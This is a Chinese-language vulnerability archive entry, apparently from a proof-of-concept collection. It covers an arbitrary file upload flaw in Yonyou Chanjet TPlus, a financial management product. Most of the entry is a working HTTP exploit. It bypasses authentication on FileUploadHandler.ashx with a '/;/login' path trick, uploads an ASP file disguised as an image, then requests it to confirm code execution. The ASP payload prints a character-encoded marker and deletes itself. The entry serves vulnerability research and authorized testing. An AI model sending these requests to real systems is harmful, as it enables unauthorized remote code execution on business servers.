---
title: 用友畅捷通-TPlus系统 /FileUploadHandler.ashx 文件上传漏洞
cve: ''
severity: 严重
type: 文件上传
vendor: 用友
product: 畅捷通TPlus
published: '2024-10-12'
poc: Public
language: http
source: https://gobysec.net/updates#Chanjet-TPlus
biupoc_url: https://poc.biu.life/ti/iNoxvx8YvFuC7C-_1EUQ_aOaVLa731jUly01WJ93WsVIA-DF2NVczofxbuM2S3RL0r9PCCMFUpU8PWlcXxFDDf7jWewmSVs8CuRiWwbTUqtruuB6U3NTED2AMaTlSNe63w
references: []
---

# 用友畅捷通-TPlus系统 /FileUploadHandler.ashx 文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/iNoxvx8YvFuC7C-_1EUQ_aOaVLa731jUly01WJ93WsVIA-DF2NVczofxbuM2S3RL0r9PCCMFUpU8PWlcXxFDDf7jWewmSVs8CuRiWwbTUqtruuB6U3NTED2AMaTlSNe63w) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：文件上传
- **影响产品**：畅捷通TPlus
- **收录日期**：2024-10-12
- **PoC 状态**：Public

## 描述

用友畅捷通-TPlus‌是由用友集团成员企业畅捷通公司开发的一款企业级财务管理工具，旨在帮助企业实现财务管理的现代化和智能化。作为畅捷通旗下的核心产品，TPlus集成了财务核算、资金管理、预算控制等多项核心功能，通过自动化和智能化的手段，提高企业财务管理效率，降低运营成本。用友畅捷通-TPlus系统接口FileUploadHandler.ashx存在任意文件上传漏洞，允许攻击者上传恶意文件到服务器，可能导致远程代码执行、网站篡改或其他形式的攻击，严重威胁系统和数据安全。

## PoC

```http
POST /tplus/SM/SetupAccount/FileUploadHandler.ashx/;/login HTTP/1.1
Host: 
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_12_6) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/92.0.2527.28 Safari/537.36
Content-Length: 554
Connection: close
Content-Type: multipart/form-data; boundary=f95ec6be8c3acff8e3edd3d910d3b9a6
Accept-Encoding: gzip

--f95ec6be8c3acff8e3edd3d910d3b9a6
Content-Disposition: form-data; name="file"; filename="123.asp"
Content-Type: image/jpeg

<%

Response.Write chr(101)&chr(49)&chr(54)&chr(53)&chr(52)&chr(50)&chr(49)&chr(49)&chr(49)&chr(48)&chr(98)&chr(97)&chr(48)&chr(51)&chr(48)&chr(57)&chr(57)&chr(97)&chr(49)&chr(99)&chr(48)&chr(51)&chr(57)&chr(51)&chr(51)&chr(55)&chr(51)&chr(99)&chr(53)&chr(98)&chr(52)&chr(51)

CreateObject("Scripting.FileSystemObject").DeleteFile(server.mappath(Request.ServerVariables("SCRIPT_NAME")))

%>


--f95ec6be8c3acff8e3edd3d910d3b9a6--










GET /tplus/Userfiles/123.asp HTTP/1.1
```

独立文件：[`pocs/2024/2024_用友畅捷通-tplus系统-fileuploadhandler-ashx-文件上传漏洞.http`](../../pocs/2024/2024_用友畅捷通-tplus系统-fileuploadhandler-ashx-文件上传漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#Chanjet-TPlus
- 无
